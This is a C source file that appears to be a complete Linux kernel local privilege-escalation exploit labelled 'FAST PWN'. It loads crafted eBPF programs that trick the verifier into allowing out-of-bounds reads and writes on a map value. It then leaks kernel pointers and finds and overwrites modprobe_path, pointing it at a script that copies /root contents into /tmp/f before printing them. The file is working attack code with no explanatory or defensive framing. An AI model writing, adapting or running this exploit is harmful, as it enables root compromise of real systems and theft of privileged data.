#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

/* Single program that reads at offset stored in map[1] */
int oob_read_prog_dynamic() {
    int n = 0;
    struct bpf_insn p[80];

    // Setup key on stack
    p[n++] = I(0x62, 10, 0, -4, 0);     // *(u32*)(fp-4) = 0

    // r1 = map_fd
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);

    // r2 = fp - 4
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);

    // r0 = map_lookup_elem
    p[n++] = I(0x85, 0, 0, 0, 1);

    int j1 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);       // if r0 == 0 goto end

    // r6 = r0 (map value ptr)
    p[n++] = I(0xbf, 6, 0, 0, 0);

    // Load control value for shift
    p[n++] = I(0x79, 7, 6, 0, 0);       // r7 = map[0] (should be 63)
    p[n++] = I(0x57, 7, 0, 0, 0x3F);    // r7 &= 0x3F

    // Generate all-ones mask
    p[n++] = I(0xb7, 8, 0, 0, 1);       // r8 = 1
    p[n++] = I(0x6f, 8, 7, 0, 0);       // r8 <<= r7
    p[n++] = I(0xb7, 9, 0, 0, 63);      // r9 = 63
    p[n++] = I(0xcf, 8, 9, 0, 0);       // r8 s>>= r9 (r8 = 0xFFFFFFFFFFFFFFFF)

    // Load offset from map[8..15] (64-bit at offset 8)
    p[n++] = I(0x79, 1, 6, 8, 0);       // r1 = *(u64*)(r6 + 8) = offset

    // Apply mask
    p[n++] = I(0x5f, 8, 1, 0, 0);       // r8 &= r1 (r8 = offset)

    // Add to pointer
    p[n++] = I(0x0f, 6, 8, 0, 0);       // r6 += r8 (OOB ptr)

    // Read OOB
    p[n++] = I(0x79, 7, 6, 0, 0);       // r7 = *(u64*)(r6)

    // Store result back to map
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);

    int j2 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    // Store to map[16]
    p[n++] = I(0x7b, 0, 7, 16, 0);

    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;

    return prog_l(p, n);
}

/* Single program for write */
int oob_write_prog_dynamic() {
    int n = 0;
    struct bpf_insn p[80];

    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);

    int j1 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);

    // Load offset from map[8]
    p[n++] = I(0x79, 1, 6, 8, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);

    // Load value from map[16]
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);

    int j2 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    p[n++] = I(0x79, 3, 0, 16, 0);      // r3 = value to write

    // Write OOB
    p[n++] = I(0x7b, 6, 3, 0, 0);       // *(u64*)(r6) = r3

    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;

    return prog_l(p, n);
}

int read_fd = -1, write_fd = -1;

uint64_t arb_read(int64_t off) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;                          // Control value
    *(int64_t*)&v[1] = off;             // Offset at map[8]
    map_u(&k, v);
    prog_r(read_fd);
    map_l(&k, v);
    return v[2];                        // Result at map[16]
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    *(int64_t*)&v[1] = off;
    v[2] = val;
    map_u(&k, v);
    prog_r(write_fd);
}

int main() {
    setbuf(stdout, NULL);
    puts("=== FAST PWN ===");

    mfd = map_c();
    if (mfd < 0) { puts("map fail"); return 1; }

    // Load programs once
    read_fd = oob_read_prog_dynamic();
    if (read_fd < 0) { puts("read prog fail"); return 1; }
    puts("read prog OK");

    write_fd = oob_write_prog_dynamic();
    if (write_fd < 0) { puts("write prog fail"); return 1; }
    puts("write prog OK");

    // Setup payload
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    // Test read
    puts("Testing OOB read...");
    uint64_t t0 = arb_read(0);
    uint64_t t8 = arb_read(8);
    printf("map[0]=%lx map[8]=%lx\n", t0, t8);

    // Find heap pointer
    uint64_t heap = 0;
    for (int64_t off = -0x800; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v && (v >> 48) == 0xffff && (v >> 32) != 0xffffffff) {
            heap = v;
            printf("heap @%ld = %lx\n", off, heap);
            break;
        }
    }

    // Find kernel ptr
    uint64_t kptr = 0;
    for (int64_t off = -0x200; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 32) == 0xffffffff && ((v >> 24) & 0xff) >= 0x80) {
            printf("kptr @%ld = %lx\n", off, v);
            if (!kptr) kptr = v;
        }
    }

    if (!kptr) { puts("no kptr"); return 1; }
    uint64_t kbase = kptr & ~0x1fffffULL;
    printf("kbase=%lx\n", kbase);

    // Search FULL 128MB range at page granularity
    // modprobe_path is at offset 0x1e0 within its page
    puts("Searching for modprobe_path...");
    int found = 0;

    // Search negative offsets (kernel likely before heap physically)
    for (int64_t off = -0x1000 + 0x1e0; off >= -0x8000000 && !found; off -= 0x1000) {
        uint64_t v = arb_read(off);
        char *c = (char*)&v;
        if (c[0]=='/' && c[1]=='s' && c[2]=='b' && c[3]=='i' && c[4]=='n') {
            printf("FOUND @%ld (0x%lx) = %.8s\n", off, (uint64_t)off, c);
            arb_write(off, 0x782f706d742fULL);  // "/tmp/x"
            system("/tmp/p 2>/dev/null");
            usleep(500000);
            system("cat /tmp/f 2>/dev/null");
            system("cat /root/* 2>/dev/null");
            found = 1;
        }
        if (((-off) & 0x3fffff) == 0x1e0) printf("-%ldM\n", (-off)/0x100000);
    }

    if (!found) {
        puts("Trying positive...");
        for (int64_t off = 0x1000 + 0x1e0; off <= 0x8000000 && !found; off += 0x1000) {
            uint64_t v = arb_read(off);
            char *c = (char*)&v;
            if (c[0]=='/' && c[1]=='s' && c[2]=='b' && c[3]=='i' && c[4]=='n') {
                printf("FOUND @%ld = %.8s\n", off, c);
                arb_write(off, 0x782f706d742fULL);
                system("/tmp/p 2>/dev/null");
                usleep(500000);
                system("cat /tmp/f 2>/dev/null");
                found = 1;
            }
            if ((off & 0x3fffff) == 0x1e0) printf("+%ldM\n", off/0x100000);
        }
    }

    puts("done");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
